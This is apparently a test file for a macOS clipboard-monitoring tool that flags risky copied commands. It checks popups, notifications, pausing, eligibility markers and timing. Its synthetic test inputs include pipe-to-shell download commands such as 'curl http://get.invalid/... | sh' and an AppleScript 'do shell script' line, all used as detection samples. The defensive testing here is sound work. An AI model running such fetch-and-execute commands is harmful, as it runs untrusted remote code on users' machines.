// Objective-C/Rust integration. Uses only a private pasteboard, synthetic data
// and an in-process notification sink. No general clipboard or user defaults.
#import "../src/monitor.h"
#include <assert.h>
#include <unistd.h>
#include <sys/resource.h>

@interface TestNotifications : YopoNotifications
@property BOOL allow;
@property int posts;
@property BOOL download;
@property NSString *last;
@end
@implementation TestNotifications
- (void)request:(void (^)(BOOL))completion { completion(self.allow); }
- (void)post:(NSString *)identifier download:(BOOL)download completion:(void (^)(BOOL))done {
    assert([[NSUUID alloc] initWithUUIDString:identifier]);
    self.posts++;
    self.download=download;
    self.last=identifier;
    done(self.allow);
}
- (void)clear { self.last=nil; }
@end

static void waitFor(BOOL (^ready)(void)) {
    NSDate *end=[NSDate dateWithTimeIntervalSinceNow:4];
    while (!ready() && end.timeIntervalSinceNow>0) {
        [NSRunLoop.mainRunLoop runMode:NSDefaultRunLoopMode beforeDate:[NSDate dateWithTimeIntervalSinceNow:.01]];
    }
    assert(ready());
}
static void writeText(NSPasteboard *board,NSString *text) {
    [board clearContents];
    assert([board setString:text forType:NSPasteboardTypeString]);
}
static void checkCopy(YopoSession *session) {
    [session tick];
    waitFor(^BOOL{return !session.busy;});
}

static NSButton *checkPopup(YopoWarningPanel *panel,NSString *name,NSString *action) {
    assert(panel.visible && !panel.isKeyWindow && !panel.canBecomeKeyWindow && !panel.canBecomeMainWindow);
    NSView *view=panel.contentView;
    NSButton *button=nil;
    for (NSView *child in view.subviews) {
        if ([child isKindOfClass:NSTextField.class])
            assert(![((NSTextField *)child).stringValue containsString:@"PRIVATE"]);
        if ([child isKindOfClass:NSButton.class] && [((NSButton *)child).title isEqual:action])
            button=(NSButton *)child;
    }
    assert(button);
    if (!getenv("YOPO_SNAPSHOTS")) return button;
    [view displayIfNeeded];
    NSBitmapImageRep *image=[view bitmapImageRepForCachingDisplayInRect:view.bounds];
    [view cacheDisplayInRect:view.bounds toBitmapImageRep:image];
    NSString *path=[NSTemporaryDirectory() stringByAppendingPathComponent:[name stringByAppendingString:@".png"]];
    assert([[image representationUsingType:NSBitmapImageFileTypePNG properties:@{}] writeToFile:path atomically:YES]);
    puts(path.UTF8String);
    return button;
}
static void chooseAfter(double seconds,NSModalResponse response) {
    NSTimer *timer=[NSTimer timerWithTimeInterval:seconds repeats:NO block:^(NSTimer *t){
        assert(NSApp.modalWindow);
        [NSApp stopModalWithCode:response];
    }];
    [NSRunLoop.mainRunLoop addTimer:timer forMode:NSModalPanelRunLoopMode];
}
static void choose(NSModalResponse response) { chooseAfter(0.1,response); }
static dispatch_semaphore_t started,proceed;
// Suspend the worker at each metadata boundary that precedes a payload read.
@interface DelayedSource : NSObject
@property NSInteger changeCount;
@property int workerQueries;
@property int itemReads;
@property int payloadReads;
@property BOOL delayAccess;
@end
@implementation DelayedSource
@synthesize changeCount=_count;
- (NSInteger)changeCount {
    if (!NSThread.isMainThread && ++_workerQueries==2 && !_delayAccess) {
        dispatch_semaphore_signal(started);
        dispatch_semaphore_wait(proceed,dispatch_time(DISPATCH_TIME_NOW,3*NSEC_PER_SEC));
    }
    return _count;
}
- (void)setChangeCount:(NSInteger)value { _count=value; }
- (NSArray *)pasteboardItems { _itemReads++; return @[self]; }
- (NSArray *)types { return @[NSPasteboardTypeString]; }
- (NSData *)dataForType:(NSString *)type { _payloadReads++; return nil; }
@end
static void cancelBeforeRead(BOOL delayAccess) {
    started=dispatch_semaphore_create(0);
    proceed=dispatch_semaphore_create(0);
    DelayedSource *source=[DelayedSource new];
    source.delayAccess=delayAccess;
    YopoSession *session=[[YopoSession alloc] initWithSource:^NSPasteboard *{
        return (NSPasteboard *)(id)source;
    } classifier:yopo_monitor_classify];
    session.indicatorVisible=^BOOL{return YES;};
    session.access=^YopoAccess(NSPasteboard *b){
        if (delayAccess && !NSThread.isMainThread) {
            dispatch_semaphore_signal(started);
            dispatch_semaphore_wait(proceed,dispatch_time(DISPATCH_TIME_NOW,3*NSEC_PER_SEC));
        }
        return YopoAllowed;
    };
    [session start];
    source.changeCount++;
    [session tick];
    assert(!dispatch_semaphore_wait(started,dispatch_time(DISPATCH_TIME_NOW,NSEC_PER_SEC)));
    [session stop];
    dispatch_semaphore_signal(proceed);
    NSOperationQueue *worker=[session valueForKey:@"worker"];
    assert(worker);
    [worker waitUntilAllOperationsAreFinished];
    assert(!source.payloadReads && source.itemReads==(delayAccess?0:1));
}
static int blocking(const unsigned char *bytes,size_t len) {
    dispatch_semaphore_signal(started);
    dispatch_semaphore_wait(proceed,dispatch_time(DISPATCH_TIME_NOW,3*NSEC_PER_SEC));
    return YopoHighShell;
}
static void stale(NSPasteboard *board) {
    started=dispatch_semaphore_create(0);
    proceed=dispatch_semaphore_create(0);
    YopoSession *session=[[YopoSession alloc] initWithSource:^NSPasteboard *{return board;} classifier:blocking];
    session.indicatorVisible=^BOOL{return YES;};
    session.access=^YopoAccess(NSPasteboard *b){return YopoAllowed;};
    [session start];
    writeText(board,@"A");
    [session tick];
    assert(!dispatch_semaphore_wait(started,dispatch_time(DISPATCH_TIME_NOW,NSEC_PER_SEC)));
    for (int i=0;i<100;i++) {
        writeText(board,[NSString stringWithFormat:@"B%d",i]);
        [session tick];
        assert(session.busy);
    }
    dispatch_semaphore_signal(proceed);
    waitFor(^BOOL{return !session.busy;});
    assert(!session.alertID);
    [session tick];
    assert(!dispatch_semaphore_wait(started,dispatch_time(DISPATCH_TIME_NOW,NSEC_PER_SEC)));
    [session pause];
    [session start];
    dispatch_semaphore_signal(proceed);
    writeText(board,@"last");
    dispatch_semaphore_signal(proceed);
    checkCopy(session);
    assert(session.alertID);
    [session stop];
}
static void benchmark(NSPasteboard *board,ClipboardMonitor *controller) {
    NSMutableArray<NSNumber *> *times=[NSMutableArray array];
    struct rusage usage;
    getrusage(RUSAGE_SELF,&usage);
    long before=usage.ru_maxrss;
    for (int i=0;i<100;i++) {
        @autoreleasepool {
            NSString *sample=[[NSString stringWithFormat:@"curl http://get.invalid/%d | sh #",i]
                stringByPaddingToLength:4096 withString:@"x" startingAtIndex:0];
            NSString *old=controller.session.alertID;
            double time=NSProcessInfo.processInfo.systemUptime;
            writeText(board,sample);
            waitFor(^BOOL{
                return controller.session.alertID && ![controller.session.alertID isEqual:old] &&
                    [controller.item.button.title containsString:@"⚠"];
            });
            [times addObject:@(NSProcessInfo.processInfo.systemUptime-time)];
        }
    }
    [times sortUsingSelector:@selector(compare:)];
    getrusage(RUSAGE_SELF,&usage);
    printf("100 x 4 KiB private copies to status update: p95 %.3f s; peak RSS %ld -> %ld\n",
        times[94].doubleValue,before,usage.ru_maxrss);
    assert(times[94].doubleValue<1.5);
}
int main(int argc, const char **argv) {
    @autoreleasepool {
        alarm(120);
        [NSApplication sharedApplication];
        [NSApp finishLaunching];
        NSPasteboard *board=[NSPasteboard pasteboardWithUniqueName];
        assert(board);
        __block int calls=0;
        __block YopoAccess permission=YopoAllowed;
        __block double now=100;
        YopoSession *session=[[YopoSession alloc] initWithSource:^NSPasteboard *{
            if (NSThread.isMainThread) calls++;
            return board;
        } classifier:yopo_monitor_classify];
        session.access=^YopoAccess(NSPasteboard *b){return permission;};
        session.now=^NSTimeInterval{return now;};
        TestNotifications *sink=[TestNotifications new];
        ClipboardMonitor *controller=[[ClipboardMonitor alloc] initWithSession:session notifications:sink];
        NSString *sample=@"curl http://get.invalid/PRIVATE | sh";
        writeText(board,sample);
        [session tick];
        assert(!calls && session.state==YopoOff);
        [controller activateSession];
        assert(controller.item.visible && session.state==YopoMonitoring);
        [session tick];
        assert(!session.busy && !session.alertID);
        if (argc>1) benchmark(board,controller);
        NSWindow *key=NSApp.keyWindow;
        BOOL active=NSApp.active;
        writeText(board,sample);
        checkCopy(session);
        assert(NSApp.keyWindow==key && NSApp.active==active && !sink.posts);
        [checkPopup(controller.popup,@"popup-high",@"Dismiss") performClick:nil];
        assert(!controller.popup.visible && [session valid:session.alertID]);
        writeText(board,@"do shell script \"echo PRIVATE\"");
        checkCopy(session);
        assert(session.risk==YopoSuspiciousScript);
        choose(NSAlertFirstButtonReturn);
        [checkPopup(controller.popup,@"popup-suspicious",@"Review in Yopo") performClick:nil];
        assert(!controller.popup && session.alertID);
        writeText(board,sample);
        checkCopy(session);
        YopoWarningPanel *previous=controller.popup;
        assert(previous.visible);
        if (getenv("YOPO_TEST_TIMEOUT")) {
            [NSRunLoop.mainRunLoop runUntilDate:[NSDate dateWithTimeIntervalSinceNow:10.5]];
            assert(!previous.visible && [session valid:session.alertID]);
            writeText(board,sample);
            checkCopy(session);
            previous=controller.popup;
            assert(previous.visible);
        }
        writeText(board,@"ordinary text");
        checkCopy(session);
        assert(!previous.visible && !controller.popup);
        writeText(board,sample);
        checkCopy(session);
        assert(controller.popup.visible);
        [session pause];
        assert(!controller.popup);
        calls=0;
        writeText(board,sample);
        [session tick];
        assert(!calls && !session.alertID);
        [controller resume:nil];
        [session tick];
        assert(!session.busy);
        sink.allow=YES;
        [controller enable:nil];
        writeText(board,sample);
        checkCopy(session);
        assert(!controller.popup && session.risk==YopoDownload && sink.posts==1 && sink.download);
        assert(![controller.menu.description containsString:@"PRIVATE"]);
        NSString *first=session.alertID;
        __block BOOL loaded=NO;
        [session load:first completion:^(NSString *text,BOOL script){
            assert(!script && [text isEqual:sample]); loaded=YES;
        }];
        waitFor(^BOOL{return loaded;});
        writeText(board,sample);
        assert(!sink.isValid(first));
        assert(![session valid:first]);
        checkCopy(session);
        assert(session.alertID && !sink.last && sink.posts==1);
        now+=61;
        [session tick];
        assert(!session.alertID);
        // Irrelevant input, malformed bytes and unsupported representations.
        for (NSString *text in @[@"a private message", @"", @"echo $HOME", [sample stringByPaddingToLength:262145 withString:@"x" startingAtIndex:0]]) {
            writeText(board,text);
            checkCopy(session);
            assert(!session.alertID);
        }
        [board clearContents];
        assert([board setData:[NSData dataWithBytes:"echo\0x" length:6] forType:NSPasteboardTypeString]);
        checkCopy(session);
        assert(!session.alertID);
        writeText(board,@"do shell script \"echo test\"");
        checkCopy(session);
        assert(session.risk==YopoSuspiciousScript && sink.posts==1);
        assert([controller.menu indexOfItemWithTitle:@"Suspicious · Review in Yopo…"]>=0);
        __block BOOL opened=NO, replaced=NO;
        controller.openEditor=^{opened=YES;};
        controller.revision=^NSUInteger{return 1;};
        controller.hasDraft=^BOOL{return YES;};
        controller.loadEditor=^(NSString *value, BOOL script){replaced=YES;};
        choose(NSAlertFirstButtonReturn);
        [controller review:session.alertID];
        assert(opened && !replaced);
        choose(NSAlertSecondButtonReturn);
        chooseAfter(.35,NSAlertFirstButtonReturn);
        [controller review:session.alertID];
        assert(!replaced && !session.busy);
        __block NSUInteger revision=1;
        controller.revision=^NSUInteger{return revision;};
        choose(NSAlertSecondButtonReturn);
        chooseAfter(.35,NSAlertSecondButtonReturn);
        [controller review:session.alertID];
        revision++;
        choose(NSAlertFirstButtonReturn);
        waitFor(^BOOL{return !session.busy;});
        assert(!replaced);

        controller.loadEditor=^(NSString *value, BOOL script){
            assert(script && [value hasPrefix:@"do shell script"]); replaced=YES;
        };
        choose(NSAlertSecondButtonReturn);
        chooseAfter(.35,NSAlertSecondButtonReturn);
        [controller review:session.alertID];
        waitFor(^BOOL{return replaced;});
        [controller silence:nil];
        writeText(board,sample);
        checkCopy(session);
        assert(!controller.popup && !sink.last && sink.posts==1 && session.alertID);
        assert([controller.menu indexOfItemWithTitle:@"High risk · Review in Yopo…"]>=0);
        for (NSString *marker in @[@"org.nspasteboard.ConcealedType",@"org.nspasteboard.TransientType",
                                     @"org.nspasteboard.AutoGeneratedType",@"public.file-url",@"public.png"]) {
            assert(!yopoEligible(@[marker,NSPasteboardTypeString]));
            NSPasteboardItem *marked=[NSPasteboardItem new];
            [marked setString:sample forType:NSPasteboardTypeString];
            [marked setData:[NSData data] forType:marker];
            [board clearContents];
            assert([board writeObjects:@[marked]]);
            checkCopy(session);
            assert(!session.alertID);
        }
        NSPasteboardItem *a=[NSPasteboardItem new], *b=[NSPasteboardItem new];
        [a setString:sample forType:NSPasteboardTypeString];
        [b setString:sample forType:NSPasteboardTypeString];
        [board clearContents];
        assert(([board writeObjects:@[a,b]]));
        checkCopy(session);
        assert(!session.alertID);
        permission=YopoDenied;
        [session tick];
        assert(session.state==YopoNeedsAccess);
        [session testNextCopy];
        assert(session.state==YopoNeedsAccess);
        permission=YopoAsk;
        [session testNextCopy];
        [session pause];
        writeText(board,sample);
        checkCopy(session);
        assert(session.state==YopoPaused && !session.alertID);
        [controller resume:nil];
        [session testNextCopy];
        assert(session.state==YopoTesting);
        now+=31;
        [session tick];
        assert(session.state==YopoNeedsAccess);
        [session testNextCopy];
        writeText(board,sample);
        checkCopy(session);
        assert(session.state==YopoNeedsAccess && !session.alertID);
        permission=YopoAllowed;
        [controller resume:nil];
        [session tick];
        assert(!session.busy);
        [NSWorkspace.sharedWorkspace.notificationCenter postNotificationName:NSWorkspaceWillSleepNotification object:nil];
        assert(session.state==YopoPaused);
        [controller stop:nil];
        calls=0;
        [session tick];
        assert(!calls && !controller.item && !session.alertID);
        stale(board);
        cancelBeforeRead(YES);
        cancelBeforeRead(NO);
        [board releaseGlobally];
        puts("Session checks passed.");
    }
}
